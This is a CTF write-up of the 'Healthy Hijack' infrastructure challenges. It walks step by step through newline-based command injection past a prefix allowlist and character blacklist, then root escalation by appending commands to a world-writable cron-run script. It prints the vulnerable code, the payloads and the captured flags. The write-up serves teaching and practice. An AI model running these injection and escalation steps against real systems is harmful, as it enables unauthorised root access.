---
id: "EX-ECD32E"
title: "Healthy Hijack 1 and 2"
date: "2026-10-11"
event: "KPMG CTF '26"
ctf: "KPMG CTF '26"
category: infra
field: infra
summary: "A system health check crossed from application input into a more trusted execution context."
tags: ["command-injection","least-privilege","infrastructure"]
status: ended
draft: false
---

# Healthy Hijack - 1

**Category:** Infrastructure  
**Objective:** Bypass the restricted command runner, escalate to root, and retrieve the flag.

## Reconnaissance

The application had a command input form that sent the `cmd` parameter to `POST /run`. It claimed that only network-debugging commands were allowed.

I tested a few commands to understand the restrictions:

- `ping -c 1 127.0.0.1` was accepted but failed due to missing raw-socket permissions (`CAP_NET_RAW`).
    
- `id`, `curl --version`, and `ip addr` were rejected with `Command not allowed`.
    
- `ping -V` and `nslookup localhost` were accepted.
    
- `nslookup localhost; id` didn't execute `id`; the input was altered before execution.
    
- `nslookup $(id)` returned a shell syntax error, indicating shell processing.
    

I then tested using a newline as a command separator:

```
nslookup localhost
id
```

This worked and returned:

```
uid=1000(appuser) gid=1000(appuser) groups=1000(appuser)
```

This confirmed arbitrary command execution as `appuser`.



## Command Injection Analysis

Using the same newline bypass, I read the application source:

```
nslookup localhost
cat app.py
```

The relevant parts were:

```
ALLOWED_COMMANDS = ["ping", "traceroute", "nslookup"]

def is_allowed(cmd):
    return any(cmd.startswith(c) for c in ALLOWED_COMMANDS)

def sanitize(user_input):
    blacklist = [";", "&", "|", "`", "$(", "<"]
    for b in blacklist:
        user_input = user_input.replace(b, "")
    return user_input
```

The application also used `subprocess.run()` with `shell=True`.

The validation only checked whether the input started with an allowed command. The sanitizer removed certain shell characters but didn't remove newline characters.

Because `shell=True` was enabled, the shell interpreted the newline as a command separator. This allowed me to execute additional commands after `nslookup`.



## System Enumeration

I started checking the filesystem:

```
nslookup localhost
ls -la / /opt /etc/cron.d
```

I found an interesting script under `/opt`:

```
-rwxrwxrwx 1 root root 58 /opt/healthcheck.sh
```

The script was owned by root but had `777` permissions, meaning any user could modify it.

I inspected its contents:

```
nslookup localhost
cat /opt/healthcheck.sh
```

```
#!/bin/sh
# System healthcheck
echo "OK" > /tmp/health.log
```



I then examined `/entrypoint.sh` and `/etc/crontab`.

The entrypoint configured cron, created the user and root flag files, and set `/root/root.txt` to permission `600`.

The cron configuration showed that `/opt/healthcheck.sh` was executed as root every 10 seconds, using jobs staggered with `sleep`.



This was a privilege-escalation opportunity: `appuser` could modify the script, and cron would execute the modified contents with root privileges.

## Privilege Escalation

I appended a command to the health-check script:

```
nslookup localhost
echo 'id > /tmp/healthcheck-proof.txt' >> /opt/healthcheck.sh
```

The command would write the executing user's identity to a temporary file when cron ran the script.

After waiting for the scheduled execution, I checked:

```
nslookup localhost
cat /tmp/healthcheck-proof.txt
```

Output:

```
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed that my injected command successfully executed as root.



## Flag Retrieval

I then attempted to append additional commands to copy `/root/root.txt` to a readable temporary location.

However, the later modification failed with `Permission denied` when writing to `/opt/healthcheck.sh`. The temporary root-flag file was not created, so the root flag wasn't recovered.

I retrieved the user flag directly:

```
nslookup localhost
cat /home/appuser/user.txt
```

**User Flag:** KPMG_CTF{FeWb7gQOGtU21edjwofcKLKz19OhPd9oGezvm_29Nwo}

![Pasted image 20261011092742](/experiments/vault-kpmg-infra-healthy-hijack-1-2/Pasted%20image%2020261011092742.png)
## Conclusion

The challenge involved two vulnerabilities:

1. **OS command injection:** Weak command validation, incomplete sanitization, and `shell=True` allowed newline-based command injection.
    
2. **Privilege escalation:** A world-writable health-check script was executed periodically by a root cron job.
    

I successfully obtained command execution as `appuser`, confirmed execution of an injected command as root, and retrieved the user flag. The root flag retrieval attempt was unsuccessful.


# Healthy Hijack - 2

**Category:** Infrastructure  
**Objective:** Escalate to root and retrieve the root flag.

## Reconnaissance

The challenge used the same restricted command runner as Part 1. From the earlier source-code analysis, I knew the application checked whether input started with `ping`, `traceroute`, or `nslookup`, removed some shell characters, and then used `subprocess.run()` with `shell=True`.

Newlines weren't filtered, so I could execute additional shell commands after an allowed command.

I first checked the scheduled jobs:

```
nslookup localhost
cat /etc/crontab
```

The crontab showed `/opt/healthcheck.sh` executing as root every 10 seconds, using six jobs staggered with `sleep`.



Next, I checked the script permissions and contents:

```
nslookup localhost
ls -l /opt/healthcheck.sh
```

Output:

```
-rwxrwxrwx 1 root root 58 /opt/healthcheck.sh
```

```
nslookup localhost
cat /opt/healthcheck.sh
```

```
#!/bin/sh
# System healthcheck
echo "OK" > /tmp/health.log
```

The script was owned by root but had `777` permissions, meaning `appuser` could modify it.

Since cron executed the script as root, any commands appended to it would also execute with root privileges.



## Exploitation

I first tried appending commands to copy the root flag into a readable temporary file:

```
nslookup localhost
printf 'cat /root/root.txt > /tmp/hh2-root.txt\nchmod 644 /tmp/hh2-root.txt\n' >> /opt/healthcheck.sh
```

After cron executed, I checked the output:

```
nslookup localhost
cat /tmp/hh2-root.txt
```

It returned:

```
OK /root/root.txt
```

This wasn't the flag. I inspected `/opt/healthcheck.sh` again and noticed:

```
echo "OK" > /tmp/health.logcat /root/root.txt > /tmp/hh2-root.txt
chmod 644 /tmp/hh2-root.txt
```

The original script didn't end with a newline, so the appended `cat` command got joined to the existing `echo` command.

The temporary file was created by root, but it contained incorrect output.





I fixed this by adding a leading `\n` to the payload:

```
nslookup localhost
printf '\ncat /root/root.txt > /tmp/hh2-root.txt\nchmod 644 /tmp/hh2-root.txt\n' >> /opt/healthcheck.sh
```

The leading newline ensured that `cat /root/root.txt` started on a separate line.

After the next cron execution, the root-owned process copied the flag to `/tmp/hh2-root.txt`, and `chmod 644` made it readable.

I waited for cron to run and retrieved the flag:

```
nslookup localhost
cat /tmp/hh2-root.txt
```

**Root Flag:**

```
KPMG_CTF{EtM65t0QoUr_yDjy-ThKBcj5RCAFTeWkbaWXXyaa2mM}
```

![Pasted image 20261011094228](/experiments/vault-kpmg-infra-healthy-hijack-1-2/Pasted%20image%2020261011094228.png)

## Conclusion

The command runner's incomplete sanitization allowed newline-based OS command injection.

I used this to modify `/opt/healthcheck.sh`, a root-owned script with world-writable permissions. Since cron executed it as root every 10 seconds, the injected commands ran with root privileges and copied the protected root flag into a readable temporary file.

**Result:** Root-level command execution confirmed and root flag retrieved.


![Pasted image 20261011094219](/experiments/vault-kpmg-infra-healthy-hijack-1-2/Pasted%20image%2020261011094219.png)

KPMG_CTF{EtM65t0QoUr_yDjy-ThKBcj5RCAFTeWkbaWXXyaa2mM}